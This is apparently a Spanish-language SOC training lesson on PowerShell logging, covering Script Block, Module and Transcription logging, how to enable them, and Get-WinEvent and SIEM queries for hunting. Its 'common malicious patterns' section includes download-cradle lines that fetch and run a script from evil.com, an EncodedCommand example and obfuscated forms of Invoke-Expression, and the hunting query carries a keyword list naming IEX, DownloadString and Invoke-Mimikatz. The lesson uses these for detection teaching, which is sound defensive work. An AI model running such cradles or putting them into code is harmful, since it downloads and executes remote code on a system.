---
created: 2025-01-01
type: lesson
module: 06-Logs-Analisis
lesson: 8
status: not-started
difficulty: beginner
tags:
  - concepto
  - logs
  - windows
  - powershell
---

# PowerShell Logging

## Resumen

> [!abstract] En una frase
> PowerShell Logging registra comandos, scripts y actividad de PowerShell, siendo critico para detectar uso malicioso de esta poderosa herramienta de Windows.

---

## Por Que es Importante

```
PowerShell es usado por atacantes para:
✓ Descargar malware (IEX, Invoke-WebRequest)
✓ Ejecutar en memoria (fileless)
✓ Movimiento lateral
✓ Robo de credenciales (Mimikatz)
✓ Persistencia

Sin logging:
- No hay visibilidad de comandos
- Ataques pasan desapercibidos

Con logging:
- Todo queda registrado
- Deteccion de obfuscation
- Forense post-incidente
```

---

## Tipos de Logging

### Module Logging (Event ID 4103)

```
Que registra:
- Ejecucion de comandos de modulos
- Pipeline execution details
- Parametros usados

Limitacion:
- Puede ser verboso
- Obfuscation puede evadirlo
```

### Script Block Logging (Event ID 4104)

```
Que registra:
- Contenido de scripts ejecutados
- Codigo desobfuscado
- Incluso codigo en memoria

RECOMENDADO:
- Captura el codigo real
- Revela obfuscation
- Critico para forense
```

### Transcription Logging

```
Que registra:
- Output completo de sesion
- Como un "video" de la sesion PS
- Guardado en archivos de texto

Util para:
- Investigacion post-incidente
- Ver exactamente que se ejecuto
```

---

## Habilitar Logging

### Via Group Policy

```
Computer Configuration → Administrative Templates →
Windows Components → Windows PowerShell

1. Turn on Module Logging → Enabled
   - Module names: *

2. Turn on PowerShell Script Block Logging → Enabled
   - [x] Log script block invocation start/stop

3. Turn on PowerShell Transcription → Enabled
   - Transcript output directory: C:\PSTranscripts
   - [x] Include invocation headers
```

### Via Registry

```powershell
# Script Block Logging
New-Item -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 1

# Module Logging
New-Item -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Name "EnableModuleLogging" -Value 1

# Transcription
New-Item -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\Transcription" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\Transcription" -Name "EnableTranscripting" -Value 1
Set-ItemProperty -Path "HKLM:\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\Transcription" -Name "OutputDirectory" -Value "C:\PSTranscripts"
```

---

## Ubicacion de Logs

```
Event Log:
Microsoft-Windows-PowerShell/Operational

Transcripts:
C:\PSTranscripts\ (o directorio configurado)
```

---

## Analisis de Eventos

### Ver Script Blocks (4104)

```powershell
# Todos los script blocks
Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-PowerShell/Operational'
    Id = 4104
} -MaxEvents 50

# Ver contenido del script
Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-PowerShell/Operational'
    Id = 4104
} | ForEach-Object {
    Write-Host "=== $($_.TimeCreated) ===" -ForegroundColor Green
    Write-Host $_.Properties[2].Value  # ScriptBlockText
    Write-Host ""
}
```

### Buscar Comandos Sospechosos

```powershell
# Buscar patrones peligrosos
$suspicious = @(
    "Invoke-Expression",
    "IEX",
    "Invoke-WebRequest",
    "DownloadString",
    "DownloadFile",
    "EncodedCommand",
    "FromBase64String",
    "Invoke-Mimikatz",
    "Net.WebClient",
    "Start-Process",
    "New-Object"
)

Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-PowerShell/Operational'
    Id = 4104
} | Where-Object {
    $script = $_.Properties[2].Value
    foreach ($pattern in $suspicious) {
        if ($script -match $pattern) { return $true }
    }
    return $false
} | ForEach-Object {
    Write-Host "=== $($_.TimeCreated) ===" -ForegroundColor Red
    Write-Host $_.Properties[2].Value
}
```

---

## Patrones Maliciosos Comunes

### Descarga y Ejecucion

```powershell
# Clasico download cradle
IEX (New-Object Net.WebClient).DownloadString('http://evil.com/script.ps1')

# Variante
IEX (iwr 'http://evil.com/script.ps1')

# Con encoding
powershell -EncodedCommand <base64>
```

### Obfuscation

```powershell
# Concatenacion
$a='Inv'+'oke'+'-Exp'+'ression'; &$a "malicious code"

# Backticks
I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n

# Variables
$env:comspec[4,15,25]-join''  # Produce "iex"
```

### Deteccion de Obfuscation

```
Script Block Logging captura el codigo DESOBFUSCADO
Incluso si atacante usa obfuscation, veras el codigo real

Buscar:
- Scripts muy largos
- Muchos backticks
- Caracteres especiales excesivos
- Base64 strings
```

---

## Casos de Uso SOC

### Investigar Ejecucion

```powershell
# Que ejecuto un usuario?
$user = "sospechoso"
Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-PowerShell/Operational'
    Id = 4104
} | Where-Object {
    $_.Message -match $user
}
```

### Timeline de PS Activity

```powershell
# Actividad de PS en las ultimas 24h
Get-WinEvent -FilterHashtable @{
    LogName = 'Microsoft-Windows-PowerShell/Operational'
    Id = 4104
    StartTime = (Get-Date).AddHours(-24)
} | Select-Object TimeCreated, @{N='Script';E={$_.Properties[2].Value.Substring(0,100)}}
```

### SIEM Queries

```
# Splunk
index=windows sourcetype=WinEventLog:Microsoft-Windows-PowerShell/Operational EventCode=4104
| rex field=Message "ScriptBlockText=(?<script>.*)"
| search script="*Invoke*" OR script="*Download*" OR script="*EncodedCommand*"

# Elastic
event.code: 4104 AND winlog.event_data.ScriptBlockText: (*Invoke* OR *Download*)
```

---

## MITRE ATT&CK

```
T1059.001 - PowerShell
T1027 - Obfuscated Files or Information
T1140 - Deobfuscate/Decode Files
T1105 - Ingress Tool Transfer
```

---

## Preguntas de Repaso

1. **Cual es la ventaja de Script Block Logging sobre Module Logging?**
2. **Que Event ID registra el contenido de scripts PowerShell?**
3. **Como busca patrones sospechosos en logs de PowerShell?**

